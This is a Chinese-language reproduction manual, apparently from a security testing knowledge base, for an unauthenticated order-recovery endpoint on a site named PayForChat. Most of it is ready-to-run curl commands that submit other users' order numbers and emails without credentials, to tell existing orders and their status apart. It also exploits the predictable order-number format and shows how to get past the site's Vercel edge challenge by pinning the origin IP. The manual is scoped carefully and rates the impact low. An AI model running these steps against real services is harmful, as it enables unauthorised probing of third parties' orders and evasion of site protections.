# PayForChat POST /api/recharge-recovery 零鉴权 + 缺订单归属校验（复现手册）

## 用途
判定「订单自助恢复 / 补单 / 找回」类端点是否做到三件事：
1. 需要会话（鉴权）；
2. 需要证明 user↔order 归属（授权）；
3. 响应不随订单是否存在/状态而分叉（防枚举）。

本条是**三条全失效**的实例：零鉴权 + 无归属校验 + 404/400 存在性分叉，且 400 文案回显订单状态。
副产品：该端点是一个匿名可达的「恢复请求」写入面（是否真正落库/触发工单，本轮未证明，不要超卖）。

## 前置条件
- 零账号、零 Cookie、零 Authorization。
- 一个订单号，格式 `PFC` + 13 位毫秒时间戳 + 6 位大写字母数字（例：`PFC179434377705120PNBL`，结构可预测）。
- 通道：`curl --noproxy '*'` 直连。主域被 Vercel Security Checkpoint 拦（403 + `x-vercel-mitigated: challenge`）时：
  `--resolve <host>:443:<源站IP>` 钉源站，或换同 deployment 的 `<project>.vercel.app`（见 kb#27256 / kb#27288）。
- 请求节奏 ≥2s；只做存在性判定，不要批量拉全量。

## 端点契约（先跑这段，排除误命中）
```bash
H=https://www.<target>
curl -sS --noproxy '*' -X OPTIONS "$H/api/recharge-recovery" -o /dev/null -D -   # 204  Allow: OPTIONS, POST
curl -sS --noproxy '*'        "$H/api/recharge-recovery" -o /dev/null -w '%{http_code}\n'  # 405
curl -sS --noproxy '*' -X POST "$H/api/recharge-recovery" -H 'Content-Type: application/json' \
  --data '' -w '\n[%{http_code}]\n'                       # 400 {"success":false,"error":"请求格式错误"}
curl -sS --noproxy '*' -X POST "$H/api/recharge-recovery" -H 'Content-Type: application/json' \
  --data '{}' -w '\n[%{http_code}]\n'                     # 400 {"success":false,"error":"请填写订单号"}
# Content-Type: application/x-www-form-urlencoded 亦 → 400「请求格式错误」（强制 JSON）
```

## 主判据三步
```bash
J='Content-Type: application/json'

# ① 阴性端：不存在的订单号 → 404
curl -sS --noproxy '*' -X POST "$H/api/recharge-recovery" -H "$J" \
  --data '{"orderNumber":"PFC1794350000000ZZZZZ0","tokenJson":"{}","contactEmail":"probe@example.com"}' \
  -w '\n[%{http_code} %{size_download}]\n'
#   404 {"success":false,"error":"订单号不存在，请核对后重试"}

# ② 阳性端（核心）：他人订单号，**完全不带 Cookie**
curl -sS --noproxy '*' -X POST "$H/api/recharge-recovery" -H "$J" --data '{
  "orderNumber":"<他人订单号>",
  "tokenJson":"{\"user\":{\"email\":\"<他人邮箱>\"},\"accessToken\":\"<>=600字符任意串>\"}",
  "contactEmail":"<他人邮箱>"
}' -w '\n[%{http_code} %{size_download}]\n'
#   400 {"success":false,"error":"当前订单状态（cancelled）不支持自助恢复，请联系客服"}
#   ★ 只要不是 401「请先登录」也不是 403「无权访问此订单」，就说明鉴权与归属校验双双缺失

# ③ 逐字节对照（排除「响应只是统一错误页」的误判）
#   a) 同一他人订单：无 Cookie        → 响应体存为 r_nocookie.txt
#   b) 同一他人订单：带本人账号 Cookie → 响应体存为 r_withcookie.txt
#   c) 自有 cancelled 订单：带本人 Cookie → r_self.txt
#   diff r_nocookie.txt r_withcookie.txt  → 必须为空
#   diff r_withcookie.txt r_self.txt      → 必须为空（证明文案只由订单状态决定，与归属无关）
```

## 三态/四态对照表（本实例实测）
| 输入 | 状态码 | 响应体 error | 推论 |
|---|---|---|---|
| 不存在单号（`PFC…ZZZZZ0`） | 404 | 订单号不存在，请核对后重试 | 订单不存在 |
| 他人订单，状态 cancelled | 400 | 当前订单状态（cancelled）不支持自助恢复… | 订单存在 + 状态 |
| 自有订单，状态 pending | 400 | 当前订单状态（pending）不支持自助恢复… | 订单存在 + 状态 |
| 自有订单，状态 cancelled | 400 | 与「他人 cancelled」逐字节相同 | 归属不参与判定 |
| 格式非法（纯数字/小写/带引号） | 400 | 订单号格式错误 | 未到查询层 |

⇒ 零凭据即可得到 **「订单是否存在」1 bit + 状态粗粒度**；不泄露 amount / status 字段以外的任何订单内容（连 status 也只以中文短语出现）。

## 字段校验顺序（实测，排错用）
`JSON 解析` → `accessToken 存在性 + 长度下限（≥600）` → `tokenJson.user.email 存在性` → `contactEmail 格式（连 a@b.com 都被拒）` → `orderNumber 格式（PFC+13位毫秒时间戳+6位大写字母数字）` → `订单存在性 404` → `状态门禁 400`。

排错含义：
- 报「请求格式错误」= 不是 JSON 或字段名错（form-urlencoded 一定失败）。
- 报「请填写订单号」= orderNumber 为空。
- 报 tokenJson/accessToken 相关 = 长度不足 600 或结构不是 `{"user":{"email":...},"accessToken":...}`。
- 报「订单号格式错误」= 没到查询层，**不能**据此判断订单是否存在。
- 过了格式校验直接 404/400 才是有意义的 oracle 结果。

## 影响边界（不超卖）
- 所有分支响应体仅 `{"success":false,"error":"..."}`：**无** amount / status / user.email / planName / productKey / chatgptEmail 回吐。
- 未取得任何成功分支，**未改写任何订单状态**；「匿名写恢复请求」只证明端点接受匿名请求，未证明落库或产生客服工单。
- 定性：访问控制缺失 + 订单存在性/状态信息泄露（low）。不要包装成「任意订单状态改写」。

## 与本站其它端点的对照（重要，别混为一谈）
本站 `/api/payment/order?orderId=` 与 `/api/orders/{id}` 对他人单回 **403「无权访问此订单」**、不存在单回 **404「订单不存在」**（见 kb#27314）。同一订单域两种实现：
- `/api/payment/order`、`/api/orders/{id}`：**归属校验正确**（403），只能枚举 id 量级。
- `/api/recharge-recovery`：**归属校验缺失**（400），且用可预测的订单号而非整数 id。
遇到这类自研站，两个面都要单独验，不能因一处 403 就认为整站鉴权一致。

## 失败/误判常见原因
- **401「请先登录」**：说明该端点在本版本已加鉴权，本条结论失效，需重新判定。
- **403「无权访问此订单」**：即归属校验存在，本条「缺归属校验」被推翻（这也正是本条的证伪条件）。
- **一路 400「请求格式错误」**：`--data` 被 shell 吞引号 / 用了 form-urlencoded / 缺 Content-Type。
- **一路 400 accessToken 相关**：token 长度 <600 或 tokenJson 是 `{}` 而非带 user.email 的对象。
- **主域 403 + x-vercel-mitigated: challenge**：是边缘质询，不是业务响应；换默认部署域或 `--resolve` 源站 IP（kb#27256 / kb#27288）。
- **走代理得 000/改写**：必须 `--noproxy '*'`。
- **过多 404 就以为路由不存在**：先用 OPTIONS 确认 `Allow: OPTIONS, POST`，再用格式合法的自建单号确认 400 分支能出。

## 证伪条件
提交他人订单号若返回 403「无权访问此订单」，则「缺少归属校验」不成立，本条应改判为阴性。